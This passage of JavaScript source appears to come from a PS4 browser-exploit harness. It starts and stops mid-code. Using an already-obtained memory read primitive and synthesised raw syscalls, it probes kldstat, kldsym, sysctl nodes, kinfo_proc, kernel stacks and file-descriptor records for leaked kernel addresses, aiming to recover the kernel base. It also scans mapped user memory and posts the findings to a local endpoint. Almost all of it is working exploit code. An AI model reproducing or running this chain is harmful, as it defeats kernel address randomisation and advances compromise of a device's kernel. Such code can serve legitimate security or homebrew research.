          lo >= 0x80000000 && lo < 0xe0000000;
      };
      const report = [];
      const logK = function (line) {
        report.push(line);
        K(line);
      };
      try {
        const pid = sc(SYS.getpid).i32;
        logK("kldprobe start pid=" + pid);
        const donor = stubAddr.get(6) || stubAddr.get(20);
        if (!donor) throw new Error("no donor stub");
        const t0 = p.read4(donor.add32(7)) >>> 0;
        const t1 = p.read4(donor.add32(11)) >>> 0;
        logK("donor " + (stubAddr.has(6) ? "close" : "getpid") +
          " tail=" + qs(t0, t1));
        if (t0 !== 0x0fca8949 || (t1 & 0xffff) !== 0xc305)
          logK("donor tail differs from 49 89 ca 0f 05 c3 - raw call may fault");

        /* Prove the raw chain on a syscall whose answer we already know
           before pointing it at the linker numbers. */
        const RAW = params.get("raw") === "1";
        const CALL = RAW ? syscallRaw : syscallSynth;
        if (RAW) logK("synth path: donor raw forced by raw=1");
        let rawOk = false;
        if (!RAW) {
          logK("synth path - getpid probe");
          try {
            const rp = CALL(20).i32;
            rawOk = rp === pid;
            logK("synth getpid=" + rp + " stub=" + pid + " match=" + rawOk);
            diag("KLD14", rawOk, "synth getpid=" + rp + " stub=" + pid);
            try {
              const mSynth = CALL(SYS.mmap, 0, 0x1000, 3, 0x1002, -1, 0);
              logK("synth mmap6 rv=" + mSynth.i32 + " at=" + qs(mSynth.lo, mSynth.hi));
              try { if (mSynth.i32 !== -1) sc(SYS.munmap, mSynth.lo, mSynth.hi, 0x1000); } catch (eMu3) {}
            } catch (eMmapSynth) {
              logK("synth mmap6 threw " + ((eMmapSynth && eMmapSynth.message) || eMmapSynth));
            }
          } catch (eSynth) {
            const synthWhy = (eSynth && eSynth.message) || eSynth;
            logK("KLD14-FAIL synth getpid threw " + synthWhy);
            diag("KLD14", false, "synth getpid threw " + synthWhy);
          }
          if (!rawOk)
            diag("KLD14", false, "synth getpid did not return a match; kld calls skipped");
        } else {
          const rawEntry = donor.add32(7);
          logK("raw donor fallback - success-only calls");
          logK("raw call getpid via donor tail=" + qs(t0, t1) +
            " entry=" + rawEntry + "  (no result after this = renderer reload)");
          try {
            const rp = CALL(20).i32;
            rawOk = rp === pid;
            logK("DMAP RAWTEST getpid rv=" + rp + " raw=0x" +
              (rp >>> 0).toString(16) + " ok=0x" +
              (pid >>> 0).toString(16) + " stub=" + pid);
            logK("raw getpid=" + rp + " stub=" + pid + " match=" + rawOk);
            diag("KLD14", rawOk, "raw getpid=" + rp + " stub=" + pid);
            try {
              const mRaw = CALL(SYS.mmap, 0, 0x1000, 3, 0x1002, -1, 0);
              const mOk = sc(SYS.mmap, 0, 0x1000, 3, 0x1002, -1, 0);
              logK("DMAP RAWTEST mmap6 rv=" + mRaw.i32 +
                " raw=" + qs(mRaw.lo, mRaw.hi) +
                " ok=" + qs(mOk.lo, mOk.hi));
              try { if (mRaw.i32 !== -1) sc(SYS.munmap, mRaw.lo, mRaw.hi, 0x1000); } catch (eMu) {}
              try { if (mOk.i32 !== -1) sc(SYS.munmap, mOk.lo, mOk.hi, 0x1000); } catch (eMu2) {}
            } catch (eMmap) {
              logK("DMAP RAWTEST mmap6 threw " + ((eMmap && eMmap.message) || eMmap));
            }
          } catch (eRaw) {
            const rawWhy = (eRaw && eRaw.message) || eRaw;
            logK("KLD14-FAIL raw getpid threw " + rawWhy);
            diag("KLD14", false, "raw getpid threw " + rawWhy);
          }
          if (!rawOk)
            diag("KLD14", false, "raw donor getpid did not return a match; kld calls skipped");
        }
        let kbase = null;
        if (rawOk) {

        let firstId = -1;
        try {
          const r = CALL(307, 0);
          firstId = r.i32;
          let en = -1;
          if (firstId < 0) { try { en = errno(); } catch (eEn) {} }
          logK("kldnext(0) -> " + firstId +
            (firstId < 0 ? " errno=" + en : ""));
        } catch (eNext) {
          logK("kldnext threw " + ((eNext && eNext.message) || eNext));
        }

        const st = rb(0x1000);
        const stv = new DataView(st);
        const statOnce = function (fid, version) {
          new Uint8Array(st).fill(0);
          stv.setUint32(0, version >>> 0, true);
          let rc = -999, en = -999;
          try {
            const r = CALL(308, fid, bufAddr(st));
            rc = r.i32;
            if (rc < 0) { try { en = errno(); } catch (eStat) {} }
          } catch (eStat2) { rc = -997; }
          return { rc: rc, en: en };
        };
        const stat = function (fid, label) {
          let r = statOnce(fid, 0x41c);
          if (r.rc !== 0 && r.en === 22) {
            const r0 = statOnce(fid, 0);
            if (r0.rc === 0) r = r0;
          }
          if (r.rc !== 0) {
            logK("kldstat " + label + " id=" + fid +
              " rv=" + r.rc + " errno=" + r.en);
            return false;
          }
          const ver = stv.getUint32(0, true);
          const sid = stv.getInt32(4, true);
          let name = "";
          for (let i = 8; i < 8 + 200; i++) {
            const c = stv.getUint8(i);
            if (!c) break;
            name += String.fromCharCode(c);
          }
          const aLo = stv.getUint32(0x408, true);
          const aHi = stv.getUint32(0x40c, true);
          const szLo = stv.getUint32(0x410, true);
          const szHi = stv.getUint32(0x414, true);
          const refs = stv.getInt32(0x418, true);
          logK("kldstat " + label + " id=" + fid + " ver=" + ver +
            " sid=" + sid + " name=" + name +
            " addr=" + qs(aLo, aHi) +
            " size=" + qs(szLo, szHi) + " refs=" + refs);
          if (kernelish(aLo, aHi)) {
            logK("KBASE-CAND kldstat " + name + " = " + qs(aLo, aHi));
            if (!kbase) kbase = qs(aLo, aHi);
          }
          return true;
        };
        const seen = {};
        let id = firstId;
        for (let n = 0; n < 32 && id > 0 && !seen[id]; n++) {
          seen[id] = 1;
          stat(id, "next");
          try {
            const r = CALL(307, id);
            id = r.i32;
          } catch (eWalk) { break; }
        }
        for (let fid = 1; fid <= 8; fid++) stat(fid, "direct");

        const syms = ["prison0", "rootvnode", "sysent", "kernbase",
          "allproc", "proc0", "kernel"];
        const sb = rb(0x100);
        const nb = rb(0x100);
        const sbdv = new DataView(sb);
        const nbu8 = new Uint8Array(nb);
        const symOnce = function (fid, nm, version) {
          new Uint8Array(sb).fill(0);
          nbu8.fill(0);
          for (let i = 0; i < nm.length; i++)
            nbu8[i] = nm.charCodeAt(i) & 0xff;
          sbdv.setUint32(0, version >>> 0, true);
          sbdv.setUint32(8, nm.length, true);
          const np = bufAddr(nb);
          sbdv.setUint32(16, np.low >>> 0, true);
          sbdv.setUint32(20, np.hi >>> 0, true);
          let rc = -999, en = -999;
          try {
            const r = CALL(337, fid, 1, bufAddr(sb));
            rc = r.i32;
            if (rc < 0) { try { en = errno(); } catch (eSymEn) {} }
          } catch (eSym) { rc = -997; }
          const vLo = sbdv.getUint32(24, true);
          const vHi = sbdv.getUint32(28, true);
          logK("kldsym fid=" + fid + " name=" + nm +
            " ver=0x" + version.toString(16) + " rv=" + rc +
            (rc < 0 ? " errno=" + en : "") +
            " value=" + qs(vLo, vHi));
          if (rc === 0 && kernelish(vLo, vHi)) {
            logK("KBASE-CAND kldsym " + nm + " = " + qs(vLo, vHi));
            if (!kbase) kbase = qs(vLo, vHi);
          }
          return { rc: rc, en: en };
        };
        const fids = [];
        if (firstId > 0) fids.push(firstId);
        for (let f = 1; f <= 3; f++)
          if (fids.indexOf(f) < 0) fids.push(f);
        for (let fi = 0; fi < fids.length; fi++) {
          for (let si = 0; si < syms.length; si++) {
            const s1 = symOnce(fids[fi], syms[si], 0x20);
            if (s1.rc !== 0 && s1.en === 22)
              symOnce(fids[fi], syms[si], 0x28);
          }
        }
        } else {
          logK("kld calls skipped - raw chain not proven");
        }

        const sweep = rb(0x40000);
        const sdv = new DataView(sweep);
        const lenB = rb(8);
        const ldv = new DataView(lenB);
        const sysctlRaw = function (mibVals, out, cap) {
          const mib = rb(mibVals.length * 4 + 8);
          const mdv = new DataView(mib);
          for (let i = 0; i < mibVals.length; i++)
            mdv.setInt32(i * 4, mibVals[i], true);
          ldv.setUint32(0, cap, true);
          ldv.setUint32(4, 0, true);
          let rc = -999, en = -999;
          try {
            const r = sc(SYS.sysctl, bufAddr(mib), mibVals.length,
              out ? bufAddr(out) : 0, bufAddr(lenB), 0, 0);
            rc = r.i32;
            if (rc !== 0) { try { en = errno(); } catch (eSys) {} }
          } catch (eSys2) { rc = -997; }
          const need = ldv.getUint32(0, true);
          return { rc: rc, en: en, need: need,
            used: Math.min(need, cap) };
        };
        let knodes = 0, khits = 0;
        for (let n = 1; n <= 400; n++) {
          const sz = sysctlRaw([1, n], null, 0);
          if (sz.rc !== 0 || sz.need === 0) continue;
          if (sz.need > sweep.byteLength) {
            logK("sysctl kern." + n + " size=" + sz.need + " skip");
            continue;
          }
          const rr = sysctlRaw([1, n], sweep, sz.need + 16);
          if (rr.rc !== 0) {
            logK("sysctl kern." + n + " rv=" + rr.rc +
              " errno=" + rr.en + " size=" + sz.need);
            continue;
          }
          knodes++;
          const used = rr.used;
          let txt = "";
          for (let i = 0; i < Math.min(used, 120); i++) {
            const c = sdv.getUint8(i);
            txt += (c >= 32 && c < 127) ? String.fromCharCode(c) : ".";
          }
          logK("sysctl kern." + n + " size=" + used + " txt=" + txt);
          let qh = 0;
          for (let off = 0; off + 8 <= used; off += 8) {
            const lo = sdv.getUint32(off, true);
            const hi = sdv.getUint32(off + 4, true);
            if (kernelish(lo, hi)) {
              qh++; khits++;
              if (qh <= 4)
                logK("KBASE-CAND sysctl kern." + n +
                  " +0x" + off.toString(16) + "=" + qs(lo, hi));
            }
          }
          let latin = "";
          const lim = Math.min(used, 16384);
          for (let i = 0; i < lim; i++)
            latin += String.fromCharCode(sdv.getUint8(i));
          const m = /ffffffff([0-9a-f]{8})/i.exec(latin);
          if (m) {
            khits++;
            logK("KBASE-CAND sysctl kern." + n + " text=" + m[0]);
          }
          if (qh > 0) logK("sysctl kern." + n + " qhits=" + qh);
        }
        logK("kldprobe done knodes=" + knodes + " khits=" + khits +
          " kbase=" + (kbase || "none"));
        diag("KLD14", !!kbase, "kldprobe done kbase=" + (kbase || "none") +
          " knodes=" + knodes + " khits=" + khits);
        try {
          await fetch("/api/finder/blob?name=ps4-1404-kldprobe", {
            method: "POST", body: report.join("\n") + "\n",
            cache: "no-store",
          });
        } catch (eBlob) {}
      } catch (eProbe) {
        logK("KLD14-FAIL kldprobe " + ((eProbe && eProbe.message) || eProbe));
        diag("KLD14", false, "kldprobe " + ((eProbe && eProbe.message) || eProbe));
      }
      finishUI(true);
      return;
    }

    if (params.get("afterglow") === "kprobe" ||
        params.get("afterglow") === "kfind") {
      /* Read-only kernel-pointer battery. No kernel write, no exploit stage.
         A: kinfo_proc for self, every qword. The tail fields ki_pcb,
            ki_kstack and ki_tdaddr are filled by fill_kinfo_thread and are
            kernel addresses unless PS4 scrubbed those too.
         B: KERN_PROC_KSTACK prints stack_sbuf_print() text, which is
            "#N <raw pc> at <sym>+<off>" - a direct kernel text leak.
         C: KERN_PROC_FILEDESC carries kf_sock_pcb, kf_sock_inpcb,
            kf_sock_unpconn and kf_pipe_addr for open descriptors.
         D: kinfo_proc for every visible pid, in case only self is scrubbed. */
      const report = [];
      const K = function (line) {
        report.push(line);
        mark("KFIND", line);
      };
      const T = function (line) {
        report.push(line);
        mark("KFIND-DETAIL", line);
      };
      const ab = function (n) {
        const b = new ArrayBuffer(n);
        keepAlive.push(b);
        return b;
      };
      const hx = function (lo, hi) {
        return "0x" + (hi >>> 0).toString(16).padStart(8, "0") +
          (lo >>> 0).toString(16).padStart(8, "0");
      };
      const kernelQ = function (dv, o) {
        const lo = dv.getUint32(o, true);
        const hi = dv.getUint32(o + 4, true);
        return {
          lo: lo, hi: hi, s: hx(lo, hi),
          kernel: hi >= 0xffff8000 &&
            !((lo >>> 0) === 0xffffffff && (hi >>> 0) === 0xffffffff),
        };
      };
      const lenBuf = ab(8);
      const sysctlCall = function (mibBuf, mibLen, outBuf, cap) {
        const ldv = new DataView(lenBuf);
        ldv.setUint32(0, cap, true);
        ldv.setUint32(4, 0, true);
        let rv = -999, en = -999;
        try {
          rv = sc(SYS.sysctl, bufAddr(mibBuf), mibLen,
            outBuf ? bufAddr(outBuf) : 0, bufAddr(lenBuf), 0, 0).i32;
          if (rv !== 0) {
            try { en = errno(); } catch (eEn) { en = -998; }
          } else {
            en = 0;
          }
        } catch (eSc) {
          rv = -997;
        }
        const used = Math.min(ldv.getUint32(0, true), cap);
        return { rv: rv, used: used, errno: en };
      };
      const mibProc = function (sub, targetPid) {
        const m = ab(16);
        const d = new DataView(m);
        d.setInt32(0, 1, true);
        d.setInt32(4, 14, true);
        d.setInt32(8, sub, true);
        d.setInt32(12, targetPid, true);
        return m;
      };
      const scanQwords = function (dv, used, label, budget) {
        let leaks = 0;
        const names = {
          0x388: "ki_pcb", 0x390: "ki_kstack",
          0x398: "ki_udata", 0x3a0: "ki_tdaddr",
        };
        for (let o = 0; o + 8 <= used; o += 8) {
          const q = kernelQ(dv, o);
          if (!q.kernel) continue;
          leaks++;
          if (budget.left > 0) {
            budget.left--;
            K("LEAK " + label + " +0x" + o.toString(16) +
              (names[o] ? " " + names[o] : "") + "=" + q.s);
          }
        }
        return leaks;
      };
      try {
        const pid = sc(SYS.getpid).i32;
        K("kprobe start pid=" + pid);

        /* A: the whole kinfo_proc, not just the first eight pointers. */
        try {
          const mibA = mibProc(1, pid);
          const bufA = ab(0x1000);
          const ra = sysctlCall(mibA, 4, bufA, 0x1000);
          K("kinfo-self rv=" + ra.rv + " errno=" + ra.errno +
            " used=" + ra.used);
          if (ra.rv === 0 && ra.used >= 0x50) {
            const dv = new DataView(bufA);
            K("kinfo-self head size=" + dv.getInt32(0, true) +
              " pid=" + dv.getInt32(0x48, true) +
              " ppid=" + dv.getInt32(0x4c, true));
            const budget = { left: 16 };
            const leaks = scanQwords(dv, ra.used, "kinfo-self", budget);
            K("kinfo-self leaks=" + leaks);
            let tail = "";
            for (let i = 0x380; i < Math.min(0x3d0, ra.used); i++)
              tail += dv.getUint8(i).toString(16).padStart(2, "0");
            T("kinfo-self tail " + tail);
            try {
              const raw = new Uint8Array(bufA, 0, ra.used);
              const rr = await fetch(
                "/api/finder/blob?name=ps4-1404-kinfo-self",
                { method: "POST", body: raw, cache: "no-store" },
              );
              T("kinfo-self blob=" + rr.status + " bytes=" + ra.used);
            } catch (eBlobA) {}
          }
        } catch (eA) {
          K("kinfo-self threw " + ((eA && eA.message) || eA));
        }

        /* B: kernel stacks. Even with no symbols, the raw pc is printed. */
        try {
          const mibB = mibProc(15, pid);
          const bufB = ab(0x8000);
          const rb = sysctlCall(mibB, 4, bufB, 0x8000);
          K("kstack rv=" + rb.rv + " errno=" + rb.errno +
            " used=" + rb.used);
          if (rb.rv === 0 && rb.used >= 16) {
            const dv = new DataView(bufB);
            const stride = 1096;
            let off = 0, n = 0, pcs = 0;
            while (off + stride <= rb.used) {
              const tid = dv.getInt32(off, true);
              const st = dv.getInt32(off + 4, true);
              let tr = "";
              for (let i = 0; i < 1024 && off + 8 + i < rb.used; i++) {
                const c = dv.getUint8(off + 8 + i);
                if (c === 0) break;
                tr += c >= 32 && c < 127 ? String.fromCharCode(c) :
                  (c === 10 ? "|" : ".");
              }
              n++;
              if (tr.length) {
                T("kstack tid=" + tid + " state=" + st +
                  " trace=" + tr.slice(0, 360));
                if (tr.indexOf("0xffff") >= 0 ||
                    tr.indexOf("ffffffff") >= 0) {
                  pcs++;
                  if (pcs <= 8)
                    K("LEAK kstack tid=" + tid + " " + tr.slice(0, 300));
                }
              }
              off += stride;
            }
            K("kstack done entries=" + n + " pc-traces=" + pcs +
              " bytes=" + rb.used);
          }
        } catch (eB) {
          K("kstack threw " + ((eB && eB.message) || eB));
        }

        /* C: kern.file ([1,15]) returns struct xfile with the raw kernel
           pointers xf_file, xf_data and xf_vnode. It only checks
           p_cansee, not p_candebug, so no debug privilege is needed. */
        try {
          const m = ab(8);
          const md = new DataView(m);
          md.setInt32(0, 1, true);
          md.setInt32(4, 15, true);
          const buf = ab(0x10000);
          const rf = sysctlCall(m, 2, buf, 0x10000);
          K("kern.file rv=" + rf.rv + " errno=" + rf.errno +
            " used=" + rf.used);
          if (rf.rv === 0 && rf.used >= 0x50) {
            const dv = new DataView(buf);
            let off = 0, n = 0, leaks = 0;
            while (off + 0x50 <= rf.used) {
              let sz = dv.getUint32(off, true);
              if (sz < 0x40 || sz > 0x200 || (sz & 7) !== 0) sz = 0x50;
              const xpid = dv.getInt32(off + 8, true);
              const xfd = dv.getInt32(off + 0x10, true);
              const xfile = kernelQ(dv, off + 0x18);
              const xtype = dv.getInt16(off + 0x20, true);
              const xdata = kernelQ(dv, off + 0x38);
              const xvnode = kernelQ(dv, off + 0x40);
              n++;
              if (xfile.kernel || xdata.kernel || xvnode.kernel) {
                leaks++;
                if (leaks <= 24)
                  K("LEAK kern.file pid=" + xpid + " fd=" + xfd +
                    " type=" + xtype + " file=" + xfile.s +
                    " data=" + xdata.s + " vnode=" + xvnode.s);
              }
              off += sz;
            }
            K("kern.file done entries=" + n + " leaks=" + leaks);
          }
        } catch (eFile) {
          K("kern.file threw " + ((eFile && eFile.message) || eFile));
        }

        /* D: filedesc. Create sockets first so there is a guaranteed
           socket entry carrying kf_sock_pcb / kf_sock_inpcb. */
        try {
          let afd = -1, pfd0 = -1, pfd1 = -1;
          try {
            afd = sc(SYS.socket, 2, 1, 0).i32;
            K("socket fd=" + afd +
              (afd < 0 ? " errno=" + errno() : ""));
          } catch (eSock) {
            K("socket threw " + ((eSock && eSock.message) || eSock));
          }
          try {
            const sv = ab(8);
            const srv = sc(SYS.socketpair, 1, 1, 0, bufAddr(sv)).i32;
            if (srv === 0) {
              const sd = new DataView(sv);
              pfd0 = sd.getInt32(0, true);
              pfd1 = sd.getInt32(4, true);
              K("socketpair fds=" + pfd0 + "," + pfd1);
            } else {
              K("socketpair rv=" + srv + " errno=" + errno());
            }
          } catch (ePair) {
            K("socketpair threw " + ((ePair && ePair.message) || ePair));
          }

          const mibC = mibProc(33, pid);
          const bufC = ab(0x20000);
          const rc = sysctlCall(mibC, 4, bufC, 0x20000);
          K("filedesc rv=" + rc.rv + " errno=" + rc.errno +
            " used=" + rc.used);
          if (rc.rv === 0 && rc.used >= 0x150) {
            const dv = new DataView(bufC);
            let off = 0, n = 0, socks = 0, pipes = 0, leaks = 0;
            while (off + 0x150 <= rc.used) {
              const sz = dv.getInt32(off, true);
              if (sz < 0x150 || (sz & 7) !== 0 || off + sz > rc.used) break;
              const type = dv.getInt32(off + 4, true);
              const fd = dv.getInt32(off + 8, true);
              n++;
              if (type === 2) {
                socks++;
                const pcb = kernelQ(dv, off + 0x130);
                const inp = kernelQ(dv, off + 0x138);
                const unp = kernelQ(dv, off + 0x140);
                T("fd " + fd + " sock pcb=" + pcb.s +
                  " inpcb=" + inp.s + " unp=" + unp.s);
                if (pcb.kernel || inp.kernel || unp.kernel) {
                  leaks++;
                  if (leaks <= 8)
                    K("LEAK filedesc fd=" + fd + " sock pcb=" + pcb.s +
                      " inpcb=" + inp.s + " unp=" + unp.s);
                }
              } else if (type === 3) {
                pipes++;
                const pa = kernelQ(dv, off + 0x130);
                const pp = kernelQ(dv, off + 0x138);
                T("fd " + fd + " pipe addr=" + pa.s + " peer=" + pp.s);
                if (pa.kernel || pp.kernel) {
                  leaks++;
                  if (leaks <= 8)
                    K("LEAK filedesc fd=" + fd + " pipe addr=" + pa.s +
                      " peer=" + pp.s);
                }
              } else {
                T("fd " + fd + " type=" + type + " size=" + sz);
              }
              off += sz;
            }
            K("filedesc done entries=" + n + " sockets=" + socks +
              " pipes=" + pipes + " leaks=" + leaks);
          }
          if (afd >= 0) { try { sc(SYS.close, afd); } catch (eC1) {} }
          if (pfd0 >= 0) { try { sc(SYS.close, pfd0); } catch (eC2) {} }
          if (pfd1 >= 0) { try { sc(SYS.close, pfd1); } catch (eC3) {} }
        } catch (eC) {
          K("filedesc threw " + ((eC && eC.message) || eC));
        }

        /* D: every visible kinfo_proc, in case only the self path is scrubbed. */
        try {
          const m = ab(16);
          const md = new DataView(m);
          md.setInt32(0, 1, true);
          md.setInt32(4, 14, true);
          md.setInt32(8, 0, true); /* KERN_PROC_ALL */
          const bufD = ab(0x40000);
          const rd = sysctlCall(m, 3, bufD, 0x40000);
          K("kinfo-all rv=" + rd.rv + " errno=" + rd.errno +
            " used=" + rd.used);
          if (rd.rv === 0 && rd.used >= 0x50) {
            const dv = new DataView(bufD);
            let off = 0, n = 0, leaks = 0;
            const budget = { left: 16 };
            while (off + 0x50 <= rd.used) {
              const sz = dv.getInt32(off, true);
              if (sz < 0x50 || (sz & 7) !== 0 || off + sz > rd.used) break;
              const entry = new DataView(bufD, off, sz);
              const ep = entry.getInt32(0x48, true);
              const l = scanQwords(entry, sz, "pid" + ep, budget);
              if (l) leaks += l;
              n++;
              off += sz;
            }
            K("kinfo-all done entries=" + n + " leaks=" + leaks);
          }
        } catch (eD) {
          K("kinfo-all threw " + ((eD && eD.message) || eD));
        }

        try {
          await fetch("/api/finder/blob?name=ps4-1404-kprobe", {
            method: "POST", body: report.join("\n") + "\n", cache: "no-store",
          });
        } catch (eBlobZ) {}
        state("kernel pointer battery done - see log", "ok");
      } catch (eProbe) {
        K("kprobe FAIL " + ((eProbe && eProbe.message) || eProbe));
      }
      finishUI(true);
      try {
        sessionStorage.setItem("ps4.kprobe.run",
          (params.get("krun") || "direct") + ":done");
      } catch (eDone) {}
      return;
    }

    if (params.get("afterglow") === "kfind") {
      /* Read-only kernel-pointer finder. Two independent sources:
         1. sysctl(KERN_PROC_PID) returns struct kinfo_proc. ki_paddr and
            ki_tdaddr are kernel virtual addresses in the FreeBSD ABI; if
            PS4 has not scrubbed them, that is a direct kernel leak.
         2. Walk the mapped user pages with the proven primitive and look
            for canonical kernel values (0xffff8... and up). A hit names
            the userland object that already carries the kernel pointer.
         Nothing here writes kernel memory and no exploit stage is run. */
      const report = [];
      const sayK = function (line) {
        report.push(line);
        /* Stage lines go to the host so a crash still names the last step.
           Hit rows stay on the TV; there can be a hundred of them. */
        if (/^HIT |^kinfo-hex |^map /.test(line)) mark("KFIND-DETAIL", line);
        else mark("KFIND", line);
      };
      const postK = function (line) {
        report.push(line);
        mark("KFIND", line);
      };
      const ab = function (n) {
        const b = new ArrayBuffer(n);
        keepAlive.push(b);
        return b;
      };
      const q = function (dv, o) {
        const lo = dv.getUint32(o, true);
        const hi = dv.getUint32(o + 4, true);
        return hi * 0x100000000 + lo;
      };
      const hx = function (lo, hi) {
        if (hi === undefined) {
          hi = Math.floor(lo / 0x100000000);
          lo = lo >>> 0;
        }
        return "0x" + (hi >>> 0).toString(16).padStart(8, "0") +
          (lo >>> 0).toString(16).padStart(8, "0");
      };
      const kernelish = function (lo, hi) {
        return hi >= 0xffff8000 &&
          !((lo >>> 0) === 0xffffffff && (hi >>> 0) === 0xffffffff);
      };
      const hexAt = function (addr, n) {
        let s = "";
        try {
          carrier.aim(addr);
          const v = carrier.view;
          for (let i = 0; i < n && i < v.length; i++)
            s += (v[i] & 0xff).toString(16).padStart(2, "0");
          carrier.restore();
        } catch (eHex) {
          s += "!";
        }
        return s;
      };
      const readQ = function (addr) {
        let lo = 0, hi = 0;
        carrier.aim(addr);
        const v = carrier.view;
        for (let i = 3; i >= 0; i--) lo = lo * 256 + (v[i] & 0xff);
        for (let i = 7; i >= 4; i--) hi = hi * 256 + (v[i] & 0xff);
        carrier.restore();
        return [lo >>> 0, hi >>> 0];
      };
      try {
        const pid = sc(SYS.getpid).i32;
        sayK("start pid=" + pid);
        sayK("sysctl kinfo enter");

        /* ---- source 1: kinfo_proc ---- */
        state("kernel finder: kinfo_proc", "warn");
        const mib = ab(16);
        const mdv = new DataView(mib);
        mdv.setInt32(0, 1, true);
        mdv.setInt32(4, 14, true);
        mdv.setInt32(8, 1, true);
        mdv.setInt32(12, pid, true);
        const kbuf = ab(0x1000);
        const klen = ab(8);
        const ldv = new DataView(klen);
        ldv.setUint32(0, 0x1000, true);
        ldv.setUint32(4, 0, true);
        const krv = sc(SYS.sysctl, bufAddr(mib), 4,
          bufAddr(kbuf), bufAddr(klen), 0, 0).i32;
        const kused = Math.min(ldv.getUint32(0, true), 0x1000);
        sayK("kinfo rv=" + krv + " used=" + kused);
        if (kused >= 0x48) {
          const kdv = new DataView(kbuf);
          const names = [
            [0x00, "structsize"], [0x04, "layout"],
            [0x08, "ki_args"], [0x10, "ki_paddr"],
            [0x18, "ki_addr"], [0x20, "ki_tracep"],
            [0x28, "ki_textvp"], [0x30, "ki_fd"],
            [0x38, "ki_vmspace"], [0x40, "ki_wchan"],
            [0x48, "ki_pid"], [0x4c, "ki_ppid"],
          ];
          for (const f of names) {
            const o = f[0];
            if (o + 8 > kused) continue;
            if (f[1] === "structsize" || f[1] === "layout" ||
                f[1] === "ki_pid" || f[1] === "ki_ppid") {
              sayK("kinfo " + f[1] + "=" + (kdv.getInt32(o, true) | 0));
              continue;
            }
            const lo = kdv.getUint32(o, true);
            const hi = kdv.getUint32(o + 4, true);
            sayK("kinfo " + f[1] + "=" + hx(lo, hi) +
              (kernelish(lo, hi) ? " KERNEL" : ""));
            if (kernelish(lo, hi)) postK("LEAK kinfo " + f[1] + "=" + hx(lo, hi));
          }
          let khex = "";
          for (let i = 0; i < kused; i++)
            khex += kdv.getUint8(i).toString(16).padStart(2, "0");
          report.push("kinfo-hex " + khex);
        } else {
          sayK("kinfo-too-small");
        }

        /* ---- thr_self, in case it returns the kernel td pointer ---- */
        const ts = sc(SYS.thr_self);
        sayK("thr_self=" + hx(ts.lo, ts.hi) +
          (kernelish(ts.lo, ts.hi) ? " KERNEL" : ""));
        if (kernelish(ts.lo, ts.hi)) postK("LEAK thr_self=" + hx(ts.lo, ts.hi));

        /* ---- source 2: mapped user pages ---- */
        state("kernel finder: vmmap", "warn");
        const mib2 = ab(16);
        const mdv2 = new DataView(mib2);
        mdv2.setInt32(0, 1, true);
        mdv2.setInt32(4, 14, true);
        mdv2.setInt32(8, 32, true);
        mdv2.setInt32(12, pid, true);
        ldv.setUint32(0, 0, true);
        ldv.setUint32(4, 0, true);
        let vrv = sc(SYS.sysctl, bufAddr(mib2), 4, 0, bufAddr(klen), 0, 0).i32;
        let need = ldv.getUint32(0, true);
        sayK("vmmap-size rv=" + vrv + " need=" + need);
        if (need > 0 && need <= 0x2000000) {
          const mbuf = ab(need + 0x10000);
          const vdv = new DataView(mbuf);
          ldv.setUint32(0, need + 0x10000, true);
          ldv.setUint32(4, 0, true);
          vrv = sc(SYS.sysctl, bufAddr(mib2), 4,
            bufAddr(mbuf), bufAddr(klen), 0, 0).i32;
          const vused = Math.min(ldv.getUint32(0, true), mbuf.byteLength);
          sayK("vmmap rv=" + vrv + " used=" + vused);
          const regions = [];
          let off = 0, nmaps = 0, total = 0;
          while (off + 0x30 <= vused) {
            const ent = vdv.getInt32(off, true);
            if (ent <= 0 || off + ent > vused) break;
            nmaps++;
            const start = q(vdv, off + 8);
            const end = q(vdv, off + 16);
            const prot = vdv.getInt32(off + 0x38, true);
            if (start >= 0x10000 && end > start) {
              const len = end - start;
              regions.push({
                start: start, end: end, prot: prot,
                len: len, hit: 0,
              });
              total += len;
            }
            off += ent;
          }
          sayK("vmmap maps=" + nmaps + " bytes=" + total +
            " regions=" + regions.length);

          const lkb = libkernelBase
            ? libkernelBase.low + libkernelBase.hi * 0x100000000
            : 0;
          const host = carrier.hostAddress || carrier.host || 0;
          const score = function (r) {
            if (lkb && r.start <= lkb && lkb < r.end) return 0;
            if (host && r.start <= host - 0x400000 &&
                host + 0x400000 <= r.end) return 1;
            const s = r.start;
            if (s >= 0x800000000 && s < 0x900000000) return 2;
            if (s >= 0x200000000 && s < 0x300000000) return 3;
            return 4;
          };
          regions.sort(function (a, b) {
            return score(a) - score(b) ||
              (a.start > b.start ? -1 : a.start < b.start ? 1 : 0);
          });

          const WIN = carrier.windowBytes || 0x100;
          const MAXSCAN = 6 * 1024 * 1024;
          let scanned = 0, hits = 0;
          for (let ri = 0; ri < regions.length && scanned < MAXSCAN; ri++) {
            const r = regions[ri];
            if (!(r.prot & 1)) continue;
            let begin = r.start, cap = r.len;
            if (score(r) === 1 && host) {
              begin = Math.max(r.start, host - 0x200000);
              cap = Math.min(r.end, host + 0x200000) - begin;
            }
            cap = Math.min(cap, 4 * 1024 * 1024, MAXSCAN - scanned);
            if (cap < 8) continue;
            state("finder scan " + hx(begin) + " +" +
              Math.floor(cap / 1024) + "k", "warn");
            for (let done = 0; done + 8 <= cap; done += WIN) {
              const c = Math.min(WIN, cap - done);
              const found = [];
              carrier.aim(begin + done);
              const v = carrier.view;
              for (let i = 0; i + 8 <= c; i += 8) {
                const lo = (v[i] | (v[i + 1] << 8) |
                  (v[i + 2] << 16) | (v[i + 3] << 24)) >>> 0;
                const hi = (v[i + 4] | (v[i + 5] << 8) |
                  (v[i + 6] << 16) | (v[i + 7] << 24)) >>> 0;
                if (kernelish(lo, hi)) {
                  r.hit++;
                  hits++;
                  if (hits <= 160)
                    found.push([begin + done + i, lo, hi]);
                }
              }
              carrier.restore();
              for (let fi = 0; fi < found.length; fi++) {
                const at = found[fi][0];
                const ctxAt = at >= r.start + 16 ? at - 16 : at;
                const ctxLen = Math.min(48, r.end - ctxAt);
                sayK("HIT " + hx(at) + " = " + hx(found[fi][1], found[fi][2]) +
                  " map=" + hx(r.start) + "+" + (at - r.start).toString(16) +
                  " prot=0x" + (r.prot >>> 0).toString(16) +
                  " ctx=" + hexAt(ctxAt, ctxLen));
              }
              if (((done + WIN) & 0x3ffff) === 0)
                mark("KFIND-PROGRESS", hx(begin) + " +" +
                  Math.floor(done / 1024) + "k hits=" + hits);
            }
            scanned += cap;
            sayK("map " + hx(r.start) + "-" + hx(r.end) +
              " prot=0x" + (r.prot >>> 0).toString(16) +
              " scan=" + Math.floor(cap / 1024) + "k hits=" + r.hit);
            if (scanned >= MAXSCAN) break;
          }
          postK("done scanned=" + Math.floor(scanned / 1024) +
